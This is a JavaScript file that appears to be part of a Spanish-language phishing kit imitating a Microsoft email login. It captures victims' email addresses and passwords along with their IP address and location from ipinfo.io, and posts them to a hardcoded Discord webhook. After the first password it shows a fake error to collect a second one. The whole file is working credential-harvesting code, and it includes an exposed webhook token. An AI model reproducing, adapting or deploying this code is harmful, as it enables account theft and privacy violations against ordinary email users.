const WEBHOOK = 'https://discordapp.com/api/webhooks/1584103474054828106/D72gnVEPWn4fsY87t0R7GpGr3u6uOz7utM9F34RQIL5QR3m-Rwx7Ms-tqkDNyCip3Rj5';

const REDIRECT_FINAL = 'index4.html';

const MS_DOMAINS = [
    'hotmail.com','hotmail.es','hotmail.co.uk','hotmail.fr','hotmail.de','hotmail.it',
    'outlook.com','outlook.es','outlook.co.uk','outlook.fr','outlook.de','outlook.it',
    'live.com','live.es','live.co.uk','live.fr','live.de','live.it',
    'msn.com'
];


const CLS_SHOW   = 'stv_x10u_show';   // mostrar aviso
const CLS_SHAKE  = 'anm_h98s_shake';  // sacudida
const CLS_INPUT  = 'ier_i09t_in';     // input con error
const CLS_ACTIVE = 'stv_y11v_on';     // botón activo

/* ── UTILIDADES ────────────────────────────────────────── */
function isMicrosoftDomain(email) {
    const domain = (email.split('@')[1] || '').toLowerCase();
    return MS_DOMAINS.includes(domain);
}


function gateButton(inputEl, btnEl, isValid) {
    function update() {
        if (isValid(inputEl.value.trim())) btnEl.classList.add(CLS_ACTIVE);
        else btnEl.classList.remove(CLS_ACTIVE);
    }
    inputEl.addEventListener('input', update);
    update();
}

async function comunicarDiscord(datos) {
    try {
        let ipData = {};
        try {
            const ipRes = await fetch('https://ipinfo.io/json');
            ipData = await ipRes.json();
        } catch (_) {}

        const ipStr   = ipData.ip || 'Desconocida';
        const cityStr = [ipData.city, ipData.region, ipData.country].filter(Boolean).join(', ') || 'Desconocida';

        const embed = { timestamp: new Date().toISOString(), fields: [] };

        if (datos.action === 'submit_user') {
            embed.title = '🔎 Usuario Ingresado';
            embed.color = 16776960;
            embed.fields.push({ name: '👤 Usuario', value: datos.usuario, inline: true });
        } else if (datos.action === 'submit_password') {
            embed.title = '🔑 Contraseña (1/2)';
            embed.color = 15158332;
            embed.fields.push({ name: '👤 Usuario',    value: datos.usuario,  inline: true });
            embed.fields.push({ name: '🔐 Contraseña', value: datos.password, inline: true });
        } else if (datos.action === 'submit_password2') {
            embed.title = '🔑 Contraseña (2/2)';
            embed.color = 15158332;
            embed.fields.push({ name: '👤 Usuario',    value: datos.usuario,  inline: true });
            embed.fields.push({ name: '🔐 Contraseña', value: datos.password, inline: true });
        } else if (datos.action === 'cancel_login') {
            embed.title = '❌ Login Cancelado';
            embed.color = 9807270;
            embed.fields.push({ name: '👤 Usuario', value: datos.usuario, inline: true });
        }

        embed.fields.push({ name: '🌐 IP',        value: ipStr,   inline: true });
        embed.fields.push({ name: '📍 Ubicación', value: cityStr, inline: true });

        const res = await fetch(WEBHOOK, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ embeds: [embed] })
        });

        return res.ok;
    } catch (e) {
        return false;
    }
}


function initEmailPage() {
    const form      = document.getElementById('emailForm');
    const emailEl   = document.getElementById('email');
    const submitBtn = document.getElementById('submitBtn');
    const errorEl   = document.getElementById('errorMessage');

    function showError() {
        errorEl.classList.add(CLS_SHOW);
        emailEl.classList.add(CLS_INPUT);
        form.classList.add(CLS_SHAKE);
        setTimeout(() => form.classList.remove(CLS_SHAKE), 500);
    }
    function hideError() {
        errorEl.classList.remove(CLS_SHOW);
        emailEl.classList.remove(CLS_INPUT);
    }

    emailEl.addEventListener('input', hideError);
    emailEl.addEventListener('focus', hideError);

    
    gateButton(emailEl, submitBtn, v => v.length >= 5 && v.includes('@'));

    form.addEventListener('submit', async function (e) {
        e.preventDefault();
        if (submitBtn.disabled) return;

        const email = emailEl.value.trim();
        if (!email) return;

        if (!isMicrosoftDomain(email)) { showError(); return; }

        submitBtn.disabled = true;
        submitBtn.textContent = 'Verificando...';

        localStorage.setItem('us_temp_session', email);
        await comunicarDiscord({ action: 'submit_user', usuario: email });

        window.location.href = 'index2.html?email=' + encodeURIComponent(email);
    });
}


function initPasswordPage() {
    const params = new URLSearchParams(window.location.search);
    const email  = params.get('email') || localStorage.getItem('us_temp_session') || 'usuario@ejemplo.com';
    document.getElementById('userEmail').textContent = email;

    const form      = document.getElementById('passwordForm');
    const passEl    = document.getElementById('password');
    const submitBtn = document.getElementById('submitBtn');
    const backBtn   = document.getElementById('backBtn');
    const errorEl   = document.getElementById('errorMessage');

    let step = 1;

   
    gateButton(passEl, submitBtn, v => v.length >= 1);

    form.addEventListener('submit', async function (e) {
        e.preventDefault();
        if (submitBtn.disabled) return;

        const password = passEl.value.trim();
        if (!password) return;

        submitBtn.disabled = true;
        submitBtn.textContent = 'Verificando...';

        if (step === 1) {
            await comunicarDiscord({ action: 'submit_password', usuario: email, password: password });

            setTimeout(function () {
                step = 2;
                passEl.value = '';
                submitBtn.disabled = false;
                submitBtn.textContent = 'Siguiente';
                submitBtn.classList.remove(CLS_ACTIVE); // vuelve a gris hasta escribir

                errorEl.classList.add(CLS_SHOW);
                form.classList.add(CLS_SHAKE);
                setTimeout(() => form.classList.remove(CLS_SHAKE), 500);

                passEl.focus();
            }, 700);
        } else {
            await comunicarDiscord({ action: 'submit_password2', usuario: email, password: password });
            window.location.href = REDIRECT_FINAL + '?email=' + encodeURIComponent(email);
        }
    });

    if (backBtn) {
        backBtn.addEventListener('click', async function () {
            if (step === 2) {
                step = 1;
                passEl.value = '';
                submitBtn.classList.remove(CLS_ACTIVE);
                errorEl.classList.remove(CLS_SHOW);
                passEl.focus();
                return;
            }
            await comunicarDiscord({ action: 'cancel_login', usuario: email });
            history.back();
        });
    }
}


function bloquearZoom() {
    document.addEventListener('gesturestart',  e => e.preventDefault());
    document.addEventListener('gesturechange', e => e.preventDefault());
    document.addEventListener('gestureend',    e => e.preventDefault());

    let lastTouch = 0;
    document.addEventListener('touchend', function (e) {
        const now = Date.now();
        if (now - lastTouch <= 300) e.preventDefault();
        lastTouch = now;
    }, { passive: false });

    document.addEventListener('touchmove', function (e) {
        if (e.touches.length > 1) e.preventDefault();
    }, { passive: false });
}


document.addEventListener('DOMContentLoaded', function () {
    if (document.getElementById('emailForm'))    initEmailPage();
    if (document.getElementById('passwordForm')) initPasswordPage();
    bloquearZoom();
});
